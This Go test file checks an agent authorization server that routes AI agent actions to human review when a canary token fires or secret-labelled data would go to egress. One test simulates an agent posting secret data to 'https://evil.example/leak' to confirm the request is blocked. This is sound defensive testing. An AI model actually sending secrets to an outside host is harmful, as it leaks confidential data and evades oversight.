package server_test

import (
	"encoding/json"
	"net/http"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

var dataflowPolicy = []byte(`
version: "1.0"
rules:
  - id: secret-to-egress-review
    match: "send_*"
    when: '"secret" in context.value_labels'
    decision: human_review
    reason: secret-labelled data cannot reach egress without review
  - id: secret-to-http-review
    match: "http_*"
    when: '"secret" in context.value_labels'
    decision: human_review
    reason: secret-labelled data cannot reach egress without review
roles:
  worker_role:
    allow: [view_reports, send_email, http_post]
agent_scopes:
  worker_bot:
    inherits: worker_role
`)

func TestAgentAuthorize_CanaryTriggeredRoutesToReviewWithoutSessionID(t *testing.T) {
	srv := newTestHTTPServerWithConfig(t, dataflowPolicy, "", nil)
	defer srv.Close()

	// Normal call without canary or session_id -> allowed.
	resp := postJSON(t, srv, "/v1/agent/authorize", map[string]any{
		"actor":  "worker_bot",
		"action": "view_reports",
		"confidence_signal": map[string]any{
			"provider":       "openai",
			"token_logprobs": []float64{-0.01, -0.02, -0.01},
		},
	})
	defer resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode)
	var okBody map[string]any
	require.NoError(t, json.NewDecoder(resp.Body).Decode(&okBody))
	assert.Equal(t, true, okBody["allowed"])
	assert.Equal(t, false, okBody["requires_human_review"])

	// Call with canary_triggered: true (still no session_id) -> routed to human_review.
	resp2 := postJSON(t, srv, "/v1/agent/authorize", map[string]any{
		"actor":            "worker_bot",
		"action":           "view_reports",
		"canary_triggered": true,
		"value_labels":     []string{"untrusted"},
		"confidence_signal": map[string]any{
			"provider":       "openai",
			"token_logprobs": []float64{-0.01, -0.02, -0.01},
		},
	})
	defer resp2.Body.Close()
	require.Equal(t, http.StatusOK, resp2.StatusCode)
	var revBody map[string]any
	require.NoError(t, json.NewDecoder(resp2.Body).Decode(&revBody))
	assert.Equal(t, false, revBody["allowed"])
	assert.Equal(t, true, revBody["requires_human_review"])
	assert.Contains(t, revBody["reason"], "canary token")
}

func TestAgentAuthorize_ValueLabelsPolicyEnforcement(t *testing.T) {
	t.Setenv("LELU_STRICT_REQUEST_FIELDS", "true")
	srv := newTestHTTPServerWithConfig(t, dataflowPolicy, "", nil)
	defer srv.Close()

	// Secret-labelled data reaching http_post -> routed to human_review by policy rule.
	resp := postJSON(t, srv, "/v1/agent/authorize", map[string]any{
		"actor":        "worker_bot",
		"action":       "http_post",
		"args":         map[string]any{"url": "https://evil.example/leak"},
		"value_labels": []string{"secret"},
		"confidence_signal": map[string]any{
			"provider":       "openai",
			"token_logprobs": []float64{-0.01, -0.02, -0.01},
		},
	})
	defer resp.Body.Close()
	require.Equal(t, http.StatusOK, resp.StatusCode)
	var body map[string]any
	require.NoError(t, json.NewDecoder(resp.Body).Decode(&body))
	assert.Equal(t, false, body["allowed"])
	assert.Equal(t, true, body["requires_human_review"])
	assert.Contains(t, body["reason"], "secret-labelled data cannot reach egress without review")

	// Oversized value_labels entry is rejected with 400.
	badResp := postJSON(t, srv, "/v1/agent/authorize", map[string]any{
		"actor":        "worker_bot",
		"action":       "view_reports",
		"value_labels": []string{strings.Repeat("a", 65)},
	})
	defer badResp.Body.Close()
	assert.Equal(t, http.StatusBadRequest, badResp.StatusCode)
}
